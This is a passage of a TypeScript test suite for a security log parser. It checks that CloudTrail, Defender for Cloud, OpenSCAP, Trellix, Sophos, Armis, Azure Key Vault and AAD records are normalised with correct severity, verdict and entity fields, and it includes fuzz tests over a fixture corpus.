// boundary is the same shape: it takes the cap off what a role may do, succeeds
// quietly, and was the quietest possible entry for the step that makes the next
// step invisible.
{
  const ct = (eventName: string) => JSON.stringify({
    eventVersion: "1.09",
    userIdentity: { type: "IAMUser", principalId: "AIDA123",
      arn: "arn:aws:iam::111122223333:user/kwong", accountId: "111122223333", userName: "kwong" },
    eventTime: "2026-08-09T17:12:03Z", eventSource: "iam.amazonaws.com", eventName,
    awsRegion: "us-east-1", sourceIPAddress: "203.0.113.44", userAgent: "aws-cli/2.15.0",
    requestParameters: { roleName: "prod-deploy-role" }, responseElements: null,
    requestID: "7d1e", eventID: "a1b2", eventType: "AwsApiCall", recipientAccountId: "111122223333",
  });
  const removed: any = parseLogLine(ct("DeleteRolePermissionsBoundary"));
  ok(removed?.level === "warn",
    `3af/3ah: removing a permissions boundary outranks routine info (got ${removed?.level})`);
  ok(/prod-deploy-role/.test(String(removed?.message)),
    "3ah: WHICH role lost its cap survives");
  const benign: any = parseLogLine(ct("GetRole"));
  ok(benign?.level === "info",
    `3ah: an ordinary read-only IAM call stays info (got ${benign?.level})`);
}


// ── 3ai. A Defender for Cloud alert names the parties involved ────────────
// `obj.name` on an ARM alert is the alert NUMBER ("2517"), and reading it ahead
// of properties.alertType made every message read "MDFC 2517" — the alert's
// identity replaced by its serial number, then written into `action` as the
// verdict. `compromisedEntity` (a RESOURCE NAME) was the severity default, so
// the level depended on whether a VM happened to be called "vm-high-01". And
// properties.entities — the host, the account, the address it talked to — was
// never read, so a high-severity host compromise named nobody to pivot on.
{
  const mdfc = (over: any) => JSON.stringify({
    id: "/subscriptions/aaa/resourceGroups/prod/providers/Microsoft.Security/locations/eastus/alerts/2517",
    name: "2517", type: "Microsoft.Security/Locations/alerts",
    properties: {
      status: "Active", timeGeneratedUtc: "2026-08-09T20:11:04Z",
      vendorName: "Microsoft", productName: "Microsoft Defender for Cloud",
      alertType: "VM_SuspiciousScreensaver",
      alertDisplayName: "Suspicious screensaver process executed",
      description: "Analysis of host data detected a screensaver process running from an unusual location",
      severity: "High", intent: "Execution", compromisedEntity: "vm-prod-01",
      entities: [
        { type: "host", hostName: "vm-prod-01" },
        { type: "account", name: "svc_deploy", ntDomain: "ACME" },
        { type: "ip", address: "185.220.101.44", location: { countryName: "Netherlands" } },
      ],
      isIncident: false, ...over,
    },
  });
  const live: any = parseLogLine(mdfc({}));
  ok(live?.source === "microsoft-defender-cloud",
    `3ai: an MDFC alert routes to Defender for Cloud (got ${live?.source})`);
  ok(!/MDFC 2517/.test(String(live?.message)),
    `3ai: the alert's identity is not its serial number (got ${String(live?.message).slice(0, 70)})`);
  ok(live?.sourceIp === "185.220.101.44",
    `3ai: the address the host talked to survives (got ${live?.sourceIp})`);
  ok(live?.hostname === "vm-prod-01", `3ai: the compromised host is named (got ${live?.hostname})`);
  ok(live?.user === "svc_deploy", `3ai: the account involved is named (got ${live?.user})`);
  ok(live?.fields?.killChainIntent === "Execution",
    `3ai: the kill-chain stage survives (got ${live?.fields?.killChainIntent})`);
  // REVERSED, for the same reason as block 3u. The original defect here was
  // that the alert NUMBER was leaking into `action`; the fix at the time put a
  // status-derived verdict there instead. But Defender for Cloud DETECTS and
  // enforces nothing, so "deny" on an Active alert and "allow" on a dismissed
  // one both assert an outcome the product never issued — and the "allow"
  // reads as "this activity was permitted". The original defect stays fixed:
  // the serial number must not appear anywhere near the verdict.
  ok(live?.action === undefined || live?.action === null || live?.action === "",
    `3ai: a detection product states no verdict (got ${live?.action})`);
  ok(!/2517/.test(String(live?.action ?? "")),
    `3ai: the alert number never reaches the verdict field (got ${live?.action})`);

  const dismissed: any = parseLogLine(mdfc({ status: "Dismissed" }));
  // The distinction that matters — a dismissed alert must not read like a live
  // one — is carried by the disposition field, not by a fabricated verdict.
  // The disposition now lands in `findingState`: a lifecycle state is not an
  // outcome, and `outcome` was skipping every unresolved finding while it held
  // one. The distinction this asserts is unchanged — read it where it lives.
  ok(String(dismissed?.fields?.findingState) !== String(live?.fields?.findingState),
    `3ai: a dismissed alert does not read like a live one ` +
    `(dismissed=${dismissed?.fields?.outcome} live=${live?.fields?.outcome})`);

  // The severity must come from the severity, not from what the VM is called.
  const named: any = parseLogLine(mdfc({ severity: "Low", compromisedEntity: "vm-high-critical-01" }));
  ok(named?.level === "info",
    `3ai: a low-severity alert on a host whose NAME contains "high" stays info (got ${named?.level})`);
}

// ── 3aj. A compliance scan with no score is not automatically clean ───────
// The level came from `score` alone and an absent score defaulted to a perfect
// 100, so a STIG report carrying only counts — 41 rules failed, the worst of them
// high severity — was filed as routine `info`.
{
  const scan = (sr: any) => JSON.stringify({ "scan-result": {
    profile: "xccdf_org.ssgproject.content_profile_stig", hostname: "db-prod-01",
    start_time: "2026-08-09T03:00:00Z", benchmark: "RHEL9 STIG", ...sr } });
  const failing: any = parseLogLine(scan({ fail: 41, pass: 92, error: 2, severity_of_highest_failure: "high" }));
  ok(failing?.level === "error",
    `3aj: 41 failed rules with a high-severity failure is not info (got ${failing?.level})`);
  // REVERSED, for the same reason as blocks 3u and 3ai above, and stated here
  // because this is the third time the same trade has been made. This block used
  // to require `deny` on a failing run. But OpenSCAP EVALUATES a benchmark; it
  // permits and refuses nothing, so `deny` on a failing scan and `allow` on a
  // clean one both assert an outcome the product never issued — and the `allow`
  // reads as "this was permitted" to any rule checking for the absence of a
  // block. The header defect of this block is about LEVEL and stays fixed; the
  // verdict clause was incidental to it.
  ok(failing?.action == null || failing?.action === "",
    `3aj: a benchmark evaluation states no verdict (got ${failing?.action})`);
  ok(failing?.fields?.rulesFailed === "41",
    `3aj: the failure count survives (got ${failing?.fields?.rulesFailed})`);

  const clean: any = parseLogLine(scan({ fail: 0, pass: 133, error: 0, score: 100 }));
  ok(clean?.level === "info", `3aj: a clean scan stays info (got ${clean?.level})`);
  // The distinction that matters — a failing run must not read like a clean one —
  // is carried by the severity and the counts, which the product DID state, not
  // by a verdict it did not. Same remedy as 3ai's `findingState`.
  ok(clean?.level !== failing?.level,
    `3aj: clean and failing scans do not present the same severity ` +
    `(clean=${clean?.level} failing=${failing?.level})`);
  ok(String(clean?.fields?.rulesFailed ?? "0") !== String(failing?.fields?.rulesFailed),
    `3aj: clean and failing scans do not present the same failure count ` +
    `(clean=${clean?.fields?.rulesFailed} failing=${failing?.fields?.rulesFailed})`);
}

// ── 3ak. Critical detections outrank warnings, and containment is a verdict ─
// Trellix EDR hardcoded `level: "warn"` while the record carried its own
// severity, so a CRITICAL Conti ransomware detection shared a level with a
// low-severity PUP — the field that said so sat in the message, unread. It also
// carried no `action`, so "quarantined" and "detected but still running" —
// opposite operational states — produced identical rows.
{
  const edr = (over: any) => JSON.stringify({
    Threats: [{ name: "Trojan-Ransom.Win32.Conti", type: "malware", severity: "critical",
      hostname: "WIN-FIN-0221", userName: "ACME\\mchen", sourceIp: "10.9.4.12",
      status: "quarantined", remediationAction: "Quarantined",
      detectionDate: "2026-08-09T21:03:00Z",
      sha256: "b1946ac92492d2347c6235b4d2611184e29a1c1d3b5f8d3a9e0c1b2a3d4e5f60", ...over }],
    firstDetected: "2026-08-09T21:03:00Z", hostName: "WIN-FIN-0221",
    MalwareDetected: true, userName: "ACME\\mchen",
  });
  const contained: any = parseLogLine(edr({}));
  ok(contained?.source === "trellix-edr", `3ak: a Trellix detection routes to Trellix (got ${contained?.source})`);
  ok(contained?.level === "error",
    `3ak: a critical ransomware detection is an error, not a warning (got ${contained?.level})`);
  ok(contained?.action != null && /deny|block/i.test(String(contained.action)),
    `3ak: a quarantined threat carries a containment verdict (got ${contained?.action})`);
  ok(String(contained?.fields?.fileHash ?? "").startsWith("b1946ac9"),
    "3ak: the sample hash survives as an IOC");

  const loose: any = parseLogLine(edr({ status: "not remediated", remediationAction: "None" }));
  ok(String(loose?.action) !== String(contained?.action),
    `3ak: an uncontained threat does not read as a contained one ` +
    `(uncontained=${loose?.action} contained=${contained?.action})`);

  const pup: any = parseLogLine(edr({ name: "PUP.Optional.Toolbar", severity: "low" }));
  ok(pup?.level !== "error",
    `3ak: a low-severity PUP does not share the ransomware's level (got ${pup?.level})`);
}

// ── 3al. A risk score is not a verdict ───────────────────────────────────
// Ranger inventories devices; it does not permit or refuse traffic. Writing
// "risk=critical" into `action` put a risk score in the verdict field, where
// every allow/deny filter reads it as neither. Critical and high also both
// landed on `warn`, so the worst finding Ranger can report shared a level with
// the second-worst.
{
  const dev = (over: any) => JSON.stringify({
    deviceType: "camera", riskLevel: "critical", macAddress: "00:1A:2B:3C:4D:5E",
    externalIp: "10.20.4.77", osType: "embedded linux", openPorts: [80, 554, 8000],
    firstSeen: "2026-08-09T07:00:00Z", networkStatus: "unmanaged",
    manufacturer: "Hikvision", deviceName: "CAM-LOBBY-02", siteName: "HQ", ...over,
  });
  const crit: any = parseLogLine(dev({}));
  ok(crit?.source === "sentinelone-ranger", `3al: a Ranger record routes to Ranger (got ${crit?.source})`);
  ok(crit?.level === "error",
    `3al: a critical-risk unmanaged device outranks a high-risk one (got ${crit?.level})`);
  ok(!/^risk=/.test(String(crit?.action ?? "")),
    `3al: the verdict field does not hold a risk score (got ${crit?.action})`);
  ok(crit?.fields?.riskLevel === "critical",
    `3al: the risk level survives in fields where it belongs (got ${crit?.fields?.riskLevel})`);
  ok(crit?.hostname === "CAM-LOBBY-02",
    `3al: the device name survives (got ${crit?.hostname})`);

  const high: any = parseLogLine(dev({ riskLevel: "high" }));
  ok(high?.level === "warn",
    `3al: a high-risk device is still a warning, not an error (got ${high?.level})`);
}


// ── 3am. One letter turned every denied secret read into an allow ─────────
// Azure writes `resultType: "Failure"`. The test looked for `Failed`, which does
// not match it — so an UNAUTHORIZED attempt on a production database password
// came out `action: "allow"` at `info`, filed as a routine permitted access.
// `resultSignature` ("Forbidden") was never read at all. Two further problems in
// the same parser: Key Vault keys its identity claims by full claim URIs, so
// every caller fell through to `appid` — the APPLICATION's id, the same
// well-known GUID for everyone using the Azure CLI, collapsing a whole tenant
// onto one grouping key — and the operation list omitted every destructive verb,
// so VaultDelete was not claimed here at all.
{
  const kv = (over: any) => JSON.stringify({
    time: "2026-08-09T22:14:03.1234567Z", category: "AuditEvent",
    operationName: "SecretGet", resultType: "Success", resultSignature: "OK",
    durationMs: "12", callerIpAddress: "203.0.113.44", correlationId: "7d1e",
    identity: { claim: {
      "http://schemas.microsoft.com/identity/claims/objectidentifier": "9f2b",
      appid: "04b07795-8ddb-461a-bbee-02f9e1bf7b46",
      "http://schemas.xmlsoap.org/ws/2005/05/identity/claims/upn": "kwong@acme.com",
    } },
    properties: { id: "https://acme-kv.vault.azure.net/secrets/db-password/abc123",
      clientInfo: "azure-cli/2.57.0" },
    resourceId: "/SUBSCRIPTIONS/AAA/RESOURCEGROUPS/PROD/PROVIDERS/MICROSOFT.KEYVAULT/VAULTS/ACME-KV",
    operationVersion: "7.4", ...over,
  });
  const allowed: any = parseLogLine(kv({}));
  const refused: any = parseLogLine(kv({
    resultType: "Failure", resultSignature: "Forbidden", resultDescription: "Caller is not authorized",
  }));
  ok(allowed?.source === "azure-key-vault", `3am: a Key Vault audit event routes to Key Vault (got ${allowed?.source})`);
  // `action` deliberately carries the OPERATION here, not the decision: the
  // shipped critical rule "Azure Key Vault Key Deleted" keys on
  // `action contains "KeyDelete"`, and every other Azure parser follows the same
  // convention. Pinned so this is not "corrected" back into a verdict, which
  // would silently stop that rule firing.
  ok(String(allowed?.action) === "SecretGet",
    `3am: action carries the Key Vault operation the cloud rules key on (got ${allowed?.action})`);
  ok(String(parseLogLine(kv({ operationName: "KeyDelete" })).action) === "KeyDelete",
    "3am: `action contains KeyDelete` — the shipped critical rule can still fire");
  // The decision therefore has to be visible on `level`, and it was not: the
  // failure test looked for "Failed" while Azure writes "Failure".
  ok(refused?.level === "warn",
    `3am: an unauthorized secret read is not routine info (got ${refused?.level})`);
  ok(refused?.level !== allowed?.level,
    `3am: refused and allowed reads are distinguishable at all ` +
    `(refused=${refused?.level} allowed=${allowed?.level})`);
  ok(/Forbidden/.test(String(refused?.message)),
    "3am: the HTTP reason for the refusal survives");

  ok(allowed?.user === "kwong@acme.com",
    `3am: the PERSON is named, not the Azure CLI's application id (got ${allowed?.user})`);
  ok(!/04b07795/.test(String(allowed?.user ?? "")),
    "3am: the well-known azure-cli app id is not the grouping key for every caller");

  const destroyed: any = parseLogLine(kv({ operationName: "VaultDelete" }));
  ok(destroyed?.source === "azure-key-vault",
    `3am: VaultDelete is claimed by Key Vault, not the generic JSON reader (got ${destroyed?.source})`);
  ok(destroyed?.category === "cloud",
    `3am: Azure's own "AuditEvent" category does not leak in as ours (got ${destroyed?.category})`);
  ok(destroyed?.level === "warn",
    `3am: destroying a vault outranks reading from one (got ${destroyed?.level})`);
  ok(/db-password/.test(String(allowed?.message)),
    "3am: WHICH secret was read still survives");
}

// ── 3an. The one Sophos outcome that means "still running" ────────────────
// `CleanedUp` maps to quarantine, but `CleanupFailed` fell through as itself — a
// value no outcome filter recognises. So the single Sophos outcome that means
// THE MALWARE IS STILL ON THE ENDPOINT sat outside the verdict vocabulary while
// the harmless successful cleanup sat inside it. And on a THREAT event
// `location` is the malware's FILE PATH, not a host, so
// "C:\Users\…\invoice.exe" was landing in `hostname` — a grouping entity, so
// every threat on one endpoint grouped under a different "host" and no
// per-endpoint threshold rule could accumulate.
{
  const sx = (type: string) => JSON.stringify({
    type, name: "Malware detected: Troj/Agent-BFG", severity: "high",
    source_info: { ip: "10.4.9.31" }, endpoint_id: "a1b2c3", endpoint_type: "computer",
    created_at: "2026-08-09T23:00:00Z", threat: "Troj/Agent-BFG",
    location: "C:\\Users\\mchen\\Downloads\\invoice.exe", user: "ACME\\mchen",
  });
  const cleaned: any = parseLogLine(sx("Event::Endpoint::Threat::CleanedUp"));
  const failed: any = parseLogLine(sx("Event::Endpoint::Threat::CleanupFailed"));
  ok(cleaned?.source === "sophos-central", `3an: a Sophos threat event routes to Sophos (got ${cleaned?.source})`);
  ok(!/[\\/]/.test(String(cleaned?.hostname ?? "")),
    `3an: a file path does not land in hostname (got ${JSON.stringify(cleaned?.hostname)})`);
  ok(cleaned?.hostname === "a1b2c3",
    `3an: the endpoint identifier is the host (got ${JSON.stringify(cleaned?.hostname)})`);
  ok(/quarantine|block|deny/i.test(String(cleaned?.action)),
    `3an: a successful cleanup reaches the containment vocabulary (got ${cleaned?.action})`);
  ok(/allow|permit/i.test(String(failed?.action)),
    `3an: a FAILED cleanup reads as not-contained, not as its own untranslated label (got ${failed?.action})`);
  ok(String(failed?.action) !== String(cleaned?.action),
    `3an: contained and uncontained do not present the same verdict ` +
    `(failed=${failed?.action} cleaned=${cleaned?.action})`);
}


// ── 3ao. A vendor's taxonomy must not become ours ─────────────────────────
// The generic JSON fallbacks passed `obj.category` through verbatim, so every
// unclaimed record donated its vendor's vocabulary to ExSIEM's: "Medical
// Devices" (Armis), "AuditEvent" (Azure Key Vault), "Enrollment" (Intune),
// "Firewall Deny" (QRadar). `category` is a filter and grouping dimension — a
// value outside the house vocabulary is invisible to every category filter and
// to every rule that scopes by one, and each vendor inventing its own bucket
// fragments the taxonomy permanently, one unclaimed record at a time.
{
  const HOUSE = new Set(["security", "network", "authentication", "endpoint", "cloud",
    "vulnerability", "system", "firewall", "application", "account_management", "threat",
    "database", "siem", "monitoring", "identity", "compliance", "waf", "policy_change",
    "email", "edr", "mdm", "itsm", "storage", "vpn", "soar", "process", "file_access",
    "privilege", "persistence", "defense_evasion", "raw", "container", "dns", "web",
    "proxy", "wireless", "virtualization", "asset_management", "ot_security",
    "network_security", "application_security", "privilege_management", "audit",
    "backup", "dlp", "iam"]);

  // Records nothing claims, each carrying a vendor category that is not ours.
  const leaks: Array<[string, string]> = [
    ["Medical Devices", JSON.stringify({ id: 88211, name: "Infusion-Pump-3B",
      ipAddress: "10.30.4.55", macAddress: "00:1B:44:11:3A:B7", category: "Medical Devices",
      manufacturer: "Baxter", riskLevel: 10, site: { name: "Hospital-North" } })],
    ["AuditEvent", JSON.stringify({ unclaimed_shape: true, category: "AuditEvent",
      operation: "nothing-claims-this", who: "nobody" })],
    ["Enrollment", JSON.stringify({ unclaimed_shape: true, category: "Enrollment",
      widget: 3, note: "no parser wants this" })],
  ];
  for (const [vendorCat, line] of leaks) {
    const r: any = parseLogLine(line);
    ok(HOUSE.has(String(r?.category)),
      `3ao: "${vendorCat}" does not become an ExSIEM category (got ${JSON.stringify(r?.category)})`);
  }

  // A pass-list, not a blocklist: a category we DO use still comes through, and
  // separators/case normalise onto one bucket rather than minting two more.
  const kept: any = parseLogLine(JSON.stringify({
    unclaimed_shape: true, category: "authentication", who: "nobody" }));
  ok(kept?.category === "authentication",
    `3ao: a house category is still honoured (got ${kept?.category})`);
  const spaced: any = parseLogLine(JSON.stringify({
    unclaimed_shape: true, category: "Account Management", who: "nobody" }));
  ok(spaced?.category === "account_management",
    `3ao: "Account Management" normalises onto the existing bucket (got ${spaced?.category})`);
}

// ── 3ap. A MAC address identifies hardware, not the product that found it ──
// SentinelOne Ranger accepted a bare `macAddress` as its own marker. Every
// asset-discovery product on the market reports one, so an Armis MEDICAL
// INFUSION PUMP — macAddress + riskLevel, no deviceType — was claimed by Ranger
// and reported under the wrong vendor with Ranger's own fields empty
// (`type=`, `ports=`, `os=`). Ranger's riskLevel also arrives as a 0-10 NUMBER
// in some exports, and a word-only test scored a 10 as `info`: the highest risk
// the product can report, filed as the lowest severity.
{
  const pump: any = parseLogLine(JSON.stringify({
    id: 88211, name: "Infusion-Pump-3B", ipAddress: "10.30.4.55",
    macAddress: "00:1B:44:11:3A:B7", category: "Medical Devices", type: "Infusion Pump",
    manufacturer: "Baxter", model: "Sigma Spectrum", operatingSystem: "embedded",
    riskLevel: 10, site: { name: "Hospital-North" }, tags: ["PHI", "unpatched"],
  }));
  ok(pump?.source !== "sentinelone-ranger",
    `3ap: an Armis medical device is not reported as a SentinelOne Ranger record (got ${pump?.source})`);

  // A genuine Ranger record — one carrying a marker only Ranger emits — still parses.
  const ranger: any = parseLogLine(JSON.stringify({
    deviceType: "camera", riskLevel: "critical", macAddress: "00:1A:2B:3C:4D:5E",
    externalIp: "10.20.4.77", osType: "embedded linux", openPorts: [80, 554, 8000],
    firstSeen: "2026-08-09T07:00:00Z", networkStatus: "unmanaged",
    manufacturer: "Hikvision", deviceName: "CAM-LOBBY-02",
  }));
  ok(ranger?.source === "sentinelone-ranger",
    `3ap: a real Ranger record still parses (got ${ranger?.source})`);

  const numeric: any = parseLogLine(JSON.stringify({
    deviceType: "printer", riskLevel: 10, openPorts: [9100], networkStatus: "managed",
    osType: "embedded", firstSeen: "2026-08-09T07:00:00Z", deviceName: "PRN-3F",
  }));
  ok(numeric?.level === "error",
    `3ap: a NUMERIC riskLevel of 10 is the highest severity, not the lowest (got ${numeric?.level})`);
  const lowNumeric: any = parseLogLine(JSON.stringify({
    deviceType: "printer", riskLevel: 2, openPorts: [9100], networkStatus: "managed",
    osType: "embedded", firstSeen: "2026-08-09T07:00:00Z", deviceName: "PRN-4F",
  }));
  ok(lowNumeric?.level === "info",
    `3ap: a numeric riskLevel of 2 stays info (got ${lowNumeric?.level})`);
}

// ── 3aq. A gate widened without reading the body it unlocks ───────────────
// parseArmisJson's GATE was widened to accept the `deviceIds` reference form
// Armis actually emits — and the BODY still read only the nested `device`
// object. So the alert parsed, and then rendered "device=? type=? category=?"
// with the device reference sitting unread in the record. Widening a gate moves
// where the information is lost; it does not stop losing it.
{
  const alert: any = parseLogLine(JSON.stringify({
    alertId: 4471, title: "Unencrypted PHI transfer detected", type: "Policy Violation",
    severity: "High", status: "Unhandled", time: "2026-08-10T09:14:00Z",
    deviceIds: [88211], description: "Device transmitted PHI over cleartext HTTP",
    connectionIds: [771], activityUUIDs: ["a1b2"],
    policyTitle: "PHI must be encrypted in transit",
  }));
  ok(alert?.source === "armis", `3aq: an Armis alert routes to Armis (got ${alert?.source})`);
  ok(!/device=\?/.test(String(alert?.message)),
    `3aq: the device reference is read, not rendered as "?" (got ${String(alert?.message).slice(0, 90)})`);
  ok(alert?.fields?.armisDeviceIds === "88211",
    `3aq: the device id survives so the alert can be joined to the asset (got ${alert?.fields?.armisDeviceIds})`);
  ok(/PHI must be encrypted/.test(String(alert?.message)) || /PHI must be encrypted/.test(String(alert?.fields?.armisPolicy ?? "")),
    "3aq: WHICH policy the device broke survives — that is the actionable half");
  ok(alert?.level === "error", `3aq: a High-severity Armis alert is an error (got ${alert?.level})`);
}


// ── 3ar. A type surprise in one field must not discard the whole record ────
// The entire ~3,000-parser JSON chain lives inside ONE try/catch. A parser that
// throws therefore does not lose a field — it aborts every parser after it AND
// the generic fallback below, so the record leaves parseJSON as null and lands
// on the raw fallback: source=unknown, level=info, category=raw, the JSON blob
// as the message. The blast radius is not even the throwing parser; a throw
// early in the chain discards records a LATER parser would have handled.
//
// This fuzz found the class. Mutating one leaf field at a time to a different
// primitive type across the JSON corpus produced 118 discard sites in 105
// parsers, and every one traced back to `normalizeLevel`, whose parameter was
// typed `string` while callers pass `obj.severity` straight through — severity
// is a NUMBER in a large share of vendor exports, and `(3).toLowerCase()` throws.
// A Sophos Central ransomware CLEANUP whose severity arrived as 3 instead of "3"
// lost its vendor, its level, its host and every field.
//
// Kept as a live fuzz rather than a fixed list of cases, because the next such
// helper will be found the same way and nobody has to think of it in advance.
{
  const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
  const jsonLines: string[] = [];
  for (const f of fs.readdirSync(dir)) {
    if (!f.endsWith(".json")) continue;
    let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
    const arr = Array.isArray(j) ? j : (j.cases || j.lines || []);
    for (const c of arr) {
      const l = typeof c === "string" ? c : c?.line;
      if (typeof l === "string" && l.trim().startsWith("{")) jsonLines.push(l);
    }
  }
  ok(jsonLines.length > 500,
    `3ar: the fuzz has a JSON corpus to work on (${jsonLines.length} lines) — a fuzz over nothing passes vacuously`);

  const MUT: Array<[string, (v: any) => any]> = [
    ["number", () => 42], ["array", (v) => [v]], ["object", () => ({ nested: "x" })],
    ["null", () => null], ["bool", () => true],
  ];
  const leafPaths = (obj: any, prefix: string, out: string[]): void => {
    if (obj === null || typeof obj !== "object") return;
    for (const k of Object.keys(obj)) {
      const p = prefix ? `${prefix}.${k}` : k;
      out.push(p);
      if (obj[k] && typeof obj[k] === "object" && !Array.isArray(obj[k])) leafPaths(obj[k], p, out);
    }
  };
  const setAt = (obj: any, p: string, val: any): void => {
    const parts = p.split("."); let cur = obj;
    for (let i = 0; i < parts.length - 1; i++) cur = cur?.[parts[i]];
    if (cur) cur[parts[parts.length - 1]] = val;
  };

  const discards: string[] = [];
  let probes = 0;
  for (const line of jsonLines) {
    let base: any; try { base = JSON.parse(line); } catch { continue; }
    let baseRes: any; try { baseRes = parseLogLine(line); } catch { continue; }
    const basePU = String(baseRes?.parserUsed ?? "");
    // Only lines a VENDOR parser claims — those are the ones with something to lose.
    if (!basePU || basePU === "raw" || basePU === "error" || basePU === "json") continue;

    const keys: string[] = []; leafPaths(base, "", keys);
    for (const kp of keys.slice(0, 40)) {
      for (const [kind, fn] of MUT) {
        const clone = JSON.parse(line);
        let holder: any = clone; const parts = kp.split(".");
        for (let i = 0; i < parts.length - 1; i++) holder = holder?.[parts[i]];
        if (!holder || typeof holder !== "object") continue;
        const prev = holder[parts[parts.length - 1]];
        if (prev !== null && typeof prev === "object") continue;
        setAt(clone, kp, fn(prev));
        probes++;
        let pu = "";
        try { pu = String((parseLogLine(JSON.stringify(clone)) as any)?.parserUsed ?? ""); }
        catch (e: any) { discards.push(`${basePU} ${kp}(${kind}) UNCAUGHT ${String(e?.message).slice(0, 50)}`); continue; }
        // A JSON line nothing claims lands on the generic `json` parser. Landing
        // on `raw`/`error` instead means the chain THREW and the record was
        // discarded — which is the defect, not a gate legitimately declining.
        if (pu === "raw" || pu === "error") discards.push(`${basePU} ${kp}(${kind}) -> ${pu}`);
        if (discards.length > 40) break;
      }
      if (discards.length > 40) break;
    }
    if (discards.length > 40) break;
  }
  // Vacuity is only meaningful when the run went the distance — the loops break
  // early once discards pile up, so asserting the probe count on a FAILING run
  // would report "probed nothing" when it actually stopped because it found
  // something. Check it only when the run is clean.
  if (discards.length === 0) {
    ok(probes > 20000,
      `3ar: the fuzz actually probed (${probes} mutations) — a fuzz that probes nothing passes vacuously`);
  }
  ok(discards.length === 0,
    `3ar: no type surprise in a single field discards the whole record ` +
    `(${discards.length} site(s): ${discards.slice(0, 4).join(" | ")})`);
  console.log(`\n  type-fuzz: ${probes} mutations, ${discards.length} records discarded`);
}


// ── 3as. An audit event names the account it was done TO ──────────────────
// Found by scanning the corpus for pivot-critical evidence present in the raw
// line and absent from the normalized record. `initiatedBy` gave the admin;
// `targetResources[].userPrincipalName` — the account acted ON — was never read.
// So every "Add user success" in a tenant was the identical string, and you
// could not answer "which accounts were created last week" from these records
// at all. Worse for role grants: the earlier modifiedProperties fix already put
// `Role.DisplayName="Global Administrator"` in the message, so the record said
// someone had become Global Administrator without saying who.
{
  const aad = (over: any) => JSON.stringify({
    time: "2026-06-29T16:44:12.000Z", category: "AuditLogs",
    tenantId: "1234abcd-12ab-34cd-56ef-1234567890ab", operationName: "Add user",
    properties: {
      activityDisplayName: "Add user", category: "UserManagement", result: "success",
      initiatedBy: { user: { userPrincipalName: "admin@contoso.com", ipAddress: "52.168.1.10" } },
      targetResources: [{ type: "User", userPrincipalName: "newhire@contoso.com",
        displayName: "New Hire", id: "9f2b" }],
      ...over,
    },
  });
  const created: any = parseLogLine(aad({}));
  ok(created?.source === "azure", `3as: an AAD audit event routes to azure (got ${created?.source})`);
  ok(created?.user === "admin@contoso.com",
    `3as: the admin who acted is still the actor (got ${created?.user})`);
  ok(/newhire@contoso\.com/.test(String(created?.message)),
    `3as: WHICH account was created survives (got ${String(created?.message).slice(0, 90)})`);
  ok(created?.fields?.targetUser === "newhire@contoso.com",
    `3as: the target lands on the established targetUser key so rules can group by it (got ${created?.fields?.targetUser})`);

  // Two creations by the same admin must not be the same record.
  const other: any = parseLogLine(aad({
    targetResources: [{ type: "User", userPrincipalName: "contractor@contoso.com", displayName: "C" }],
  }));
  ok(String(other?.message) !== String(created?.message),
    "3as: two Add-user events by one admin do not produce identical records");

  // The privilege-escalation case: the role was already surfaced; the person was not.
  const escalation: any = parseLogLine(JSON.stringify({
    time: "2026-06-29T16:50:00.000Z", category: "AuditLogs", operationName: "Add member to role",
    properties: {
      activityDisplayName: "Add member to role", category: "RoleManagement", result: "success",
      initiatedBy: { user: { userPrincipalName: "admin@contoso.com", ipAddress: "52.168.1.10" } },
      targetResources: [{ type: "User", userPrincipalName: "contractor@contoso.com",
        modifiedProperties: [{ displayName: "Role.DisplayName", newValue: "\"Global Administrator\"" }] }],
    },
  }));
  ok(/Global Administrator/.test(String(escalation?.message)),
    "3as: the granted role still survives");
  ok(/contractor@contoso\.com/.test(String(escalation?.message)),
    `3as: and WHO received Global Administrator survives (got ${String(escalation?.message).slice(0, 110)})`);

  // Only principals — an audit record also lists directory objects and policies,
  // and folding those in would bury the account under noise.
  const policyOnly: any = parseLogLine(JSON.stringify({
    time: "2026-06-29T17:00:00.000Z", category: "AuditLogs", operationName: "Update policy",
    properties: {
      result: "success",
      initiatedBy: { user: { userPrincipalName: "admin@contoso.com" } },
      targetResources: [{ type: "Policy", displayName: "Conditional Access Baseline" }],
    },
  }));
  ok(policyOnly?.fields?.targetUser === undefined,
    `3as: a Policy target is not recorded as a target USER (got ${policyOnly?.fields?.targetUser})`);
}


// ── 3at. A level must never RISE as severity falls ────────────────────────
// Walk a severity ladder — critical, high, medium, low, informational — through
// every parser the corpus reaches, and flag any parser whose level goes UP as the
// severity goes down. The scan found 16, in two shapes:
//
//   critical scored BELOW high (8 parsers). `critical` simply had no arm, so the
//   vendor's HIGHEST severity fell past `high` into the default. A CRITICAL
//   Microsoft Graph security alert, a CRITICAL Azure Sentinel incident and a
//   CRITICAL Defender for Identity alert each scored `info` while a HIGH one
//   scored `error` — the worst records filed as the least important. This is the
//   same shape normalizeLevel's own comment already describes for "emergency".
//
//   informational scored ABOVE low (8 more). Those maps default unknown
//   severities to `warn`, and `informational` was not a key — so the least
//   important finding outranked the second-least.
//
// Kept as a live ladder rather than fixed cases: the next parser added with a
// gap in its severity map is caught without anyone remembering to check.
{
  const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
  const jsonLines: string[] = [];
  for (const f of fs.readdirSync(dir)) {
    if (!f.endsWith(".json")) continue;
    let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
    const arr = Array.isArray(j) ? j : (j.cases || j.lines || []);
    for (const c of arr) {
      const l = typeof c === "string" ? c : c?.line;
      if (typeof l === "string" && l.trim().startsWith("{")) jsonLines.push(l);
    }
  }
  const RANK: Record<string, number> = { debug: 0, info: 1, warn: 2, error: 3 };
  const LADDER = ["critical", "high", "medium", "low", "informational"];
  const SEVKEY = /^(severity|Severity|priority|Priority|riskLevel|risk_level|sev|level|Level|threatLevel|criticality)$/;
  const sevPaths = (obj: any, prefix: string, out: string[]): void => {
    if (!obj || typeof obj !== "object") return;
    for (const k of Object.keys(obj)) {
      const p = prefix ? prefix + "." + k : k;
      const v = obj[k];
      if (SEVKEY.test(k) && (typeof v === "string" || typeof v === "number")) out.push(p);
      if (v && typeof v === "object" && !Array.isArray(v)) sevPaths(v, p, out);
    }
  };
  const setAt = (obj: any, p: string, val: any): void => {
    const parts = p.split("."); let cur = obj;
    for (let i = 0; i < parts.length - 1; i++) cur = cur?.[parts[i]];
    if (cur) cur[parts[parts.length - 1]] = val;
  };

  const inversions: string[] = [];
  let ladders = 0;
